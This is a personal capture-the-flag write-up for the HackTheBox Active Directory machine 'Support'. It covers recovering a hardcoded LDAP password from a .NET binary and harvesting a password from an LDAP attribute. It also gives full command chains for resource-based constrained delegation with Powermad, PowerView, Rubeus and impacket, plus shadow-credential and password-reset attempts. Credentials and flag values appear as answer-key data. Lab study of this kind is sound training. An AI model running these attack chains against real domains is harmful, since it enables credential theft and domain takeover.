# Enumeration

| Property              | Value        |
| --------------------- | ------------ |
| IP                    | 10.10.11.174 |
| OS family             |              |
| Ports                 | DC ports     |
| Domain                | support.htb  |
| Hostname              | DC           |
| Web server            |              |
| Web server language   |              |
| Web server frameworks |              |

## Foothold
Initial enumeration
- Interesting ports: SMB, LDAP, Kerberos, WinRM

SMB
- Find `support-tools` share with interesting tools and zip files in it
	- putty -> could find creds on machine
	- UserInfo.exe doesn't have much info on the internet, could be vulnerable
		- `string UserInfo.exe` reveals strings
			- C:\Users\0xdf\source\repos\UserInfo\obj\Release\UserInfo.pdb -> so user 0xdf
			- User k__backingfield
		- UserInfo.exe.config defines a "public key token": b03f5f7f11d50a3a
		- Tried running `wine UserInfo.exe`, but it can't connect to the domain
		- `rg -i pass UserInfo.exe --binary --text` finds several strings
			- a0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E
			- armando
			- ldapa
			- a0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E
		- `nxc smb $ip -u users.txt -p passwords.txt --continue-on-success` finds that ``
		- Check out UserInfo.exe with `Avalonia ILSpy` -> there's a `private static string` called `enc_password` with  value `0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E`, which is similar to what we found in the binary with `rg` before
			- `LdapQuery()` tries to authenticate as user `ldap` with a password retrieved as the result of `Protected.getPassword()`, which decodes the encoded password from before and XORs the result with the key `armando`
			- Decode the routine in Python to get `nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz`
			- `nxc smb $ip -u users.txt -p 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' --continue-on-success` authenticates for the user `ldap`
- Can now access new shares as `ldap` and execute `ldap` queries
	- `smbclient -U $user'%'$pass //$ip/SYSVOL` finds more files
	- `ldapsearch -x -H ldap://$ip -b 'dc=support,dc=htb' -D "$user@$dom" -w $pass > ldapsearch_results.txt` gets info on all groups, users, and computers.
	- User `support` has an `info` property with content `Ironside47pleasure40Watchful`

Protected.getPassword()
```csharp
byte[] array = Convert.FromBase64String(enc_password);
byte[] array2 = array;
for (int i = 0; i < array.Length; i++)
{
	array2[i] = (byte)((uint)(array[i] ^ key[i % key.Length]) ^ 0xDFu);
}
return Encoding.Default.GetString(array2);
```

Decoding the password in Python 3
```python
from base64 import b64decode
decoded_pw = b64decode('0Nv32PTwgYjzg9/8j5TbmvPd3e7WhtWWyuPsyO76/Y+U193E')
key = 'armando'

for i in range(len(decoded_pw)):
	result.append(chr(decoded_pw[i] ^ ord(key[i % len(key)])  ^ 0xDF))
print(''.join(result))  # nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz
```

Commands
```bash
nmap -T4 -sS -p- -oN nmap.txt $ip && getports nmap.txt
nxc smb $ip -u guest -p '' --shares
smbclient -U 'guest%' //$ip/support-tools
strings UserInfo.exe  # Finds username for k__BackingField
rg -i pass --binary --text UserInfo.exe
ridenum $ip 500 5000 guest ''  # Finds many usernames, but no backingfield

# Use Avalonia ILSpy to check out UserInfo.exe and find credentials
nxc smb $ip -u users.txt -p 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' --continue-on-success
nxc smb $ip -u 'ldap' -p 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz'

smbclient -U $user'%'$pass //$ip/SYSVOL
ldapsearch -x -H ldap://$ip -b 'dc=support,dc=htb' -D "$user@$dom" -w $pass > ldapsearch_results.txt  # Grabs all domain info
nxc smb $ip -u support -p 'Ironside47pleasure40Watchful' --shares  # No new info
evil-winrm -i $ip -u support -p $supportpass
```
## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| Kernel version |       |
| OS name        |       |
| Mounts         |       |
Logged in as `support`
- Use BloodHound to find more info
- Not sure if hostname is `DC` or `MANAGEMENT` -> it's `DC`, as given by `enum4linux-ng`

Commands
```bash
# ABusing GenericAll permission over the domain -> didn't work for some reason, but might be mixed with the on-host approach for ease of use
impacket-addcomputer -method LDAPS -computer-name 'duncancomputer' -computer-pass 'duncanisgoed!' -dc-ip $ip $dom/$user:$pass
impacket-rbcd -delegate-from 'evilComputer' -delegate-to DC -action 'write'  $dom/$user:$pass
impacket-getST -spn 'cifs/dc.support.htb' -impersonate Administrator -dc-ip $ip 'domain/controlledaccountwithSPN:SomePassword'

# Shadow Credentials attack with pyWhisker
git clone https://github.com/ShutdownRepo/pywhisker.git
python3 ./pywhisker.py -d $dom -u 'support' -p $supportpass --target administrator --action add  # Insufficient rights

# ldap_shell method -> only works with regular LDAP auth in this case, not LDAPS
# Useful when you have GenericAll permissions over a user
ldap_shell $dom/$user:$pass -dc-ip $ip
change_password administrator duncanisgoed!
```

GenericAll exploitation commands on host (requires powerview.ps1, powermad.ps1, Rubeus.exe)
```powershell
. .\powermad.ps1
. .\powerview.ps1

$TargetComputer = "dc"

# Add a new machine account that we control
New-MachineAccount -MachineAccount duncancomputer -Password $(ConvertTo-SecureString 'duncanisgoed!' -AsPlainText -Force)
$evilComputerSid = Get-DomainComputer duncancomputer | Select -Expand objectsid

# Build the new raw security descriptor with this computer account as the principal
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($evilComputerSid))"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $TargetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

# Use Rubeus.exe to create and pass a TGT
.\Rubeus.exe hash /password:duncanisgoed! /user:duncancomputer /domain:support.htb
.\Rubeus.exe s4u /user:duncancomputer$ /rc4:C46DF8CD79B9A923564B9DF1D4B9189A /impersonateuser:administrator /msdsspn:cifs/dc.support.htb /ptt

# Copy the last ticket of the output of the previous `Rubeus.exe s4u` command into ticket.kirbi.b64 on your Linux machine
base64 -d ticket.kirbi.b64 > ticket.kirbi
impacket-ticketConverter ticket.kirbi ticket.ccache
KRB5CCNAME=ticket.ccache impacket-psexec $dom/administrator@dc.$dom -k -no-pass # Requires dc.support.htb to be defined in /etc/hosts. Necessary for some reason.
```

Longer version with comments
```powershell
. .\powermad.ps1
. .\powerview.ps1

# $username = 'support'
$TargetComputer = "dc"  # maybe dc.support.htb

# verify the GenericWrite permissions on $TargetComputer
# $AttackerSID = Get-DomainUser $env:username -Properties objectsid | Select -Expand objectsid  # Can also be the GroupSID of the attacker!
# $ACE = Get-DomainObjectACL $TargetComputer | ?{$_.SecurityIdentifier -match $AttackerSID}
# $ACE
# ConvertFrom-SID $ACE.SecurityIdentifier

# add a new machine account that we control
New-MachineAccount -MachineAccount duncancomputer -Password $(ConvertTo-SecureString 'duncanisgoed!' -AsPlainText -Force)
$evilComputerSid = Get-DomainComputer duncancomputer | Select -Expand objectsid

# Verify that this property is empty
Get-DomainComputer $TargetComputer | select name,msds-allowedtoactonbehalfofotheridentity | fl

# build the new raw security descriptor with this computer account as the principal
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($evilComputerSid))"
$SDBytes = New-Object byte[] ($SD.BinaryLength)  # Get SDDL bytes
$SD.GetBinaryForm($SDBytes, 0)
# set new security descriptor for 'msds-allowedtoactonbehalfofotheridentity'
Get-DomainComputer $TargetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

# confirming the security descriptor add
# $RawBytes = Get-DomainComputer $TargetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity' | select -expand msds-allowedtoactonbehalfofotheridentity
# $Descriptor = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $RawBytes, 0
# $Descriptor.DiscretionaryAcl

# get the hashed forms of the plaintext -> use the rc4_hmac value for the next step
.\Rubeus.exe hash /password:duncanisgoed! /user:duncancomputer /domain:support.htb

# execute Rubeus' s4u process against $TargetComputer
#   EF266C6B963C0BB683941032008AD47F == 'Summer2018!'
#   impersonating "harmj0y" (a DA) to the cifs sname for the target computer (primary)
.\Rubeus.exe s4u /user:duncancomputer$ /rc4:C46DF8CD79B9A923564B9DF1D4B9189A /impersonateuser:administrator /msdsspn:cifs/dc.support.htb /ptt


# cleanup - clear msds-allowedtoactonbehalfofotheridentity
Get-DomainComputer $TargetComputer | Set-DomainObject -Clear 'msds-allowedtoactonbehalfofotheridentity'
```
# Data
Users

| Username        | Password                               | Hash | Email | Comments |
| --------------- | -------------------------------------- | ---- | ----- | -------- |
| k__BackingField |                                        |      |       |          |
| 0xdf            |                                        |      |       |          |
| support         | `Ironside47pleasure40Watchful`         |      |       |          |
| ldap            | `nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz` |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | a04efb7269f91ca1a3277a97a2690933 |
| -------- | -------------------------------- |
| root.txt | 1a091d1944cae5e30008c9e7b1ca2d7f |
# Lessons learned
Misc
- AD boxes or DC IPs can still be useful to add to the /etc/hosts file when we need to connect to them through tools, especially custom ones
- Should probably install a Windows VM for help in checking out binaries by running them
	- Download [dnSpy](https://github.com/dnSpy/dnSpy/releases) and x64dbg on it for debugging Windows binaries
	- Can use [Avalonia ILSpy](https://github.com/icsharpcode/AvaloniaILSpy) for .NET decompiling on Linux
- Can monitor LDAP authentication attempts in Wireshark if they're going to or from our IP
- Get domain info with `ldapsearch` when you obtain credentials -> look for "info" properties, comments, or other fields with free user input that might contain credentials
- When BloodHound exploits aren't working exactly as expected, (1) just try anyway if just the verification steps are failing or (2) look up the concepts explained in the description instead of following the exploitation commands directly.
